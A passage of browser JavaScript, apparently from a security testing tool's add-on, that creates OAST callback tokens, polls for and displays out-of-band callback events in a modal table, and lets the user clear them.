            const keys = Object.keys(oastState.tokens);
            if (keys.length > 0) {
              oastState.activeToken = keys[keys.length - 1];
            }
          }
          updateOastBadge();
          if (isOastModalOpen()) {
            renderOastTokenInfo();
            renderOastEventsTable();
          }
        }
      } catch (err) {
        if (!silent) {
          showToast(`Failed to load OAST events: ${err.message}`, "error");
        }
      } finally {
        oastState.inFlight = false;
      }
    }

    async function createOastToken(label = "operator", notify = false) {
      if (oastState.creatingToken) return;
      oastState.creatingToken = true;
      try {
        const res = await apiPost("/api/oast/tokens", { label });
        if (res && res.token) {
          oastState.activeToken = res.token;
          if (res.bridge_ip) {
            oastState.bridgeIp = res.bridge_ip;
            try {
              window.sessionStorage.setItem(
                OAST_BRIDGE_CACHE_KEY,
                res.bridge_ip,
              );
            } catch (_) {}
          }
          oastState.tokens[res.token] = {
            created_at: res.created_at || new Date().toISOString(),
            label: res.label || label,
          };
          renderOastTokenInfo();
          if (notify) {
            showToast(
              `Generated new OAST token: ${res.token}`,
              "success",
              2500,
            );
          }
        }
      } catch (err) {
        showToast(`Failed to create OAST token: ${err.message}`, "error");
      } finally {
        oastState.creatingToken = false;
      }
    }

    function scheduleOastPolling() {
      if (oastState.pollTimer) {
        clearTimeout(oastState.pollTimer);
        oastState.pollTimer = null;
      }
      const interval = isOastModalOpen()
        ? OAST_POLL_OPEN_MS
        : OAST_POLL_CLOSED_MS;
      oastState.pollTimer = setTimeout(async () => {
        await fetchOastEvents(true);
        scheduleOastPolling();
      }, interval);
    }

    async function openOastModal() {
      const modal = getEl("oastModal");
      if (!modal) return;
      modal.classList.remove("hidden");
      scheduleOastPolling();

      await fetchOastEvents(false);
      if (
        !oastState.activeToken ||
        Object.keys(oastState.tokens).length === 0 ||
        !oastState.bridgeIp
      ) {
        await createOastToken("default", false);
      } else {
        renderOastTokenInfo();
      }
      renderOastEventsTable();
      if (typeof refreshIcons === "function") refreshIcons(modal);
    }

    function closeOastModal() {
      const modal = getEl("oastModal");
      if (!modal || modal.classList.contains("hidden")) return;
      modal.classList.add("hidden");
      scheduleOastPolling();
    }

    async function clearOastEvents() {
      try {
        await apiFetch("/api/oast/events", { method: "DELETE" });
        oastState.events = [];
        oastState.expandedIds.clear();
        updateOastBadge();
        renderOastEventsTable();
        showToast("Cleared all OAST events.", "info", 2200);
      } catch (err) {
        showToast(`Failed to clear OAST events: ${err.message}`, "error");
      }
    }

    const btnOpenOast = getEl("btnOpenOast");
    if (btnOpenOast) {
      btnOpenOast.addEventListener("click", openOastModal);
    }

    const btnCloseOast = getEl("btnCloseOast");
    if (btnCloseOast) {
      btnCloseOast.addEventListener("click", closeOastModal);
    }

    const btnOastNewToken = getEl("btnOastNewToken");
    if (btnOastNewToken) {
      btnOastNewToken.addEventListener("click", () =>
        createOastToken("operator", true),
      );
    }

    const btnOastClear = getEl("btnOastClear");
    if (btnOastClear) {
      btnOastClear.addEventListener("click", clearOastEvents);
    }

    const oastModal = getEl("oastModal");
    if (oastModal) {
      oastModal.addEventListener("click", (e) => {
        if (e.target === oastModal) {
          closeOastModal();
        }
      });
    }

    const oastEventsTable = getEl("oastEventsTable");
    if (oastEventsTable) {
      oastEventsTable.addEventListener("click", (e) => {
        const copyBtn = e.target.closest("[data-oast-copy-body]");
        if (copyBtn) {
          e.stopPropagation();
          const evId = copyBtn.getAttribute("data-oast-copy-body");
          const ev = oastState.events.find((x) => String(x.id) === evId);
          if (ev) copyTextWithToast(ev.body || "", "Copied request body!");
          return;
        }
        const rowOrToggle = e.target.closest(
          "[data-oast-toggle], [data-oast-row]",
        );
        if (rowOrToggle) {
          const evId =
            rowOrToggle.getAttribute("data-oast-toggle") ||
            rowOrToggle.getAttribute("data-oast-row");
          if (!evId) return;
          if (oastState.expandedIds.has(evId)) {
            oastState.expandedIds.delete(evId);
          } else {
            oastState.expandedIds.add(evId);
          }
          renderOastEventsTable();
        }
      });
    }

    document.addEventListener("keydown", (e) => {
      if (e.key === "Escape" && isOastModalOpen()) {
        e.preventDefault();
        closeOastModal();
      }
    });

    // Startup OAST poll
    fetchOastEvents(true).finally(scheduleOastPolling);
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", initAddon);
  } else {
    initAddon();
  }
})();
